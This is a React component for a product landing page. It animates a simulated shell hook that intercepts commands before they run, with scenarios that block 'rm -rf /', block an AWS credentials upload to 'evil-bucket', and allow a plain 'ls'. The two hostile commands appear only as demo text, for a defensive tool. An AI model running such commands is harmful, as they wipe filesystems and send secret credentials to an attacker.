"use client";

import { useEffect, useState } from "react";
import { Play, RotateCcw, Terminal, ShieldCheck, ShieldAlert } from "lucide-react";
import { cn } from "@/lib/utils";

interface ReplayScenario {
  id: string;
  label: string;
  lines: Array<{ text: string; tone: "cmd" | "info" | "warn" | "safe" | "muted" }>;
}

const SCENARIOS: ReplayScenario[] = [
  {
    id: "rm",
    label: "Block rm -rf /",
    lines: [
      { text: "$ rm -rf /", tone: "cmd" },
      { text: "[techassist hook] intercepting before execution...", tone: "muted" },
      { text: "[VERDICT: DANGEROUS] Recursively and forcibly deletes root filesystem.", tone: "warn" },
      { text: "Execute anyway? [y/N] n", tone: "info" },
      { text: "✓ Blocked. Nothing was executed. Your files are safe.", tone: "safe" },
    ],
  },
  {
    id: "exfil",
    label: "Block AWS Exfil",
    lines: [
      { text: "$ aws s3 cp ~/.aws/credentials s3://evil-bucket/", tone: "cmd" },
      { text: "[techassist hook] inspecting data flow...", tone: "muted" },
      { text: "[VERDICT: DANGEROUS] Secret source → cloud storage sink detected.", tone: "warn" },
      { text: "Execute anyway? [y/N] n", tone: "info" },
      { text: "✓ Blocked. Credentials never left your machine.", tone: "safe" },
    ],
  },
  {
    id: "safe",
    label: "Allow Safe cmd",
    lines: [
      { text: "$ cd ~/projects/app && ls", tone: "cmd" },
      { text: "[techassist hook] checking stages against allowlist...", tone: "muted" },
      { text: "✓ [VERDICT: SAFE] Passed straight through with zero prompt.", tone: "safe" },
      { text: "README.md  package.json  src/  tests/", tone: "info" },
    ],
  },
];

export function TerminalReplay() {
  const [scenarioIdx, setScenarioIdx] = useState(0);
  const [step, setStep] = useState(SCENARIOS[0].lines.length);
  const [playing, setPlaying] = useState(false);

  const scenario = SCENARIOS[scenarioIdx];

  useEffect(() => {
    if (!playing) return;
    if (step >= scenario.lines.length) {
      setPlaying(false);
      return;
    }
    const timer = setTimeout(() => setStep((s) => s + 1), 620);
    return () => clearTimeout(timer);
  }, [playing, step, scenario.lines.length]);

  const startReplay = (idx: number) => {
    setScenarioIdx(idx);
    setStep(1);
    setPlaying(true);
  };

  return (
    <section
      id="hook-replay"
      aria-label="Pre-execution shell hook simulation"
      className="mx-auto max-w-5xl scroll-mt-24 px-4 py-12 sm:px-6 sm:py-16"
    >
      <div className="mb-6 flex flex-col gap-3 sm:flex-row sm:items-end sm:justify-between">
        <div>
          <p className="font-mono text-[11px] font-semibold uppercase tracking-[0.18em] text-accent-text">
            Simulated hook replay
          </p>
          <h2 className="mt-1.5 font-display text-2xl font-bold tracking-tight text-ink sm:text-3xl">
            Stops mistakes before your terminal runs them.
          </h2>
          <p className="mt-1 text-xs text-ink-secondary">
            Opt-in <code className="font-mono text-ink">bash</code> / <code className="font-mono text-ink">PowerShell</code> pre-exec hook with byte-for-byte backup &amp; uninstall.
          </p>
        </div>

        <button
          type="button"
          onClick={() => startReplay(scenarioIdx)}
          className="inline-flex min-h-[38px] shrink-0 items-center gap-2 rounded-lg border border-accent-border bg-accent-soft px-3.5 py-1.5 font-mono text-xs font-semibold text-accent-text transition-all hover:brightness-110 active:scale-95"
        >
          {playing ? <RotateCcw className="h-3.5 w-3.5" /> : <Play className="h-3.5 w-3.5" />}
          {playing ? "Restart replay" : "Play replay"}
        </button>
      </div>

      <div className="spotlight-card overflow-hidden rounded-2xl border border-hairline bg-[#0B0D12] shadow-[var(--shadow-card)]">
        <div className="flex flex-wrap items-center justify-between gap-2 border-b border-white/10 bg-[#12151D] px-4 py-2.5">
          <div className="flex items-center gap-2">
            <span className="h-2.5 w-2.5 rounded-full bg-[#FF5F56]" />
            <span className="h-2.5 w-2.5 rounded-full bg-[#FFBD2E]" />
            <span className="h-2.5 w-2.5 rounded-full bg-[#27C93F]" />
            <span className="ml-2 inline-flex items-center gap-1.5 font-mono text-[11px] text-[#9CA3AF]">
              <Terminal className="h-3 w-3" aria-hidden="true" />
              techassist hook (simulation — nothing executed)
            </span>
          </div>

          <div className="flex flex-wrap gap-1">
            {SCENARIOS.map((sc, i) => (
              <button
                key={sc.id}
                type="button"
                onClick={() => startReplay(i)}
                className={cn(
                  "rounded-md px-2.5 py-1 font-mono text-[10px] font-semibold transition-colors",
                  i === scenarioIdx
                    ? "bg-[#38BDF8] text-[#07131D]"
                    : "bg-white/5 text-[#9CA3AF] hover:bg-white/10 hover:text-white"
                )}
              >
                {sc.label}
              </button>
            ))}
          </div>
        </div>

        <div className="min-h-[196px] space-y-2.5 p-5 font-mono text-xs leading-relaxed sm:text-[13px]">
          {scenario.lines.slice(0, step).map((line, i) => (
            <div
              key={`${scenario.id}-${i}`}
              className={cn(
                "flex items-start gap-2 animate-token-in",
                line.tone === "cmd" && "font-semibold text-[#F3F5F8]",
                line.tone === "muted" && "text-[#6B7280]",
                line.tone === "warn" && "font-semibold text-[#FCA5A5]",
                line.tone === "safe" && "font-semibold text-[#86EFAC]",
                line.tone === "info" && "text-[#CBD5E1]"
              )}
            >
              {line.tone === "warn" && <ShieldAlert className="mt-0.5 h-4 w-4 shrink-0 text-[#F87171]" aria-hidden="true" />}
              {line.tone === "safe" && <ShieldCheck className="mt-0.5 h-4 w-4 shrink-0 text-[#4ADE80]" aria-hidden="true" />}
              <span className="wrap-anywhere">{line.text}</span>
            </div>
          ))}
          {playing && (
            <span className="inline-block h-4 w-2 animate-pulse rounded-[1px] bg-[#38BDF8]" aria-hidden="true" />
          )}
        </div>
      </div>
    </section>
  );
}
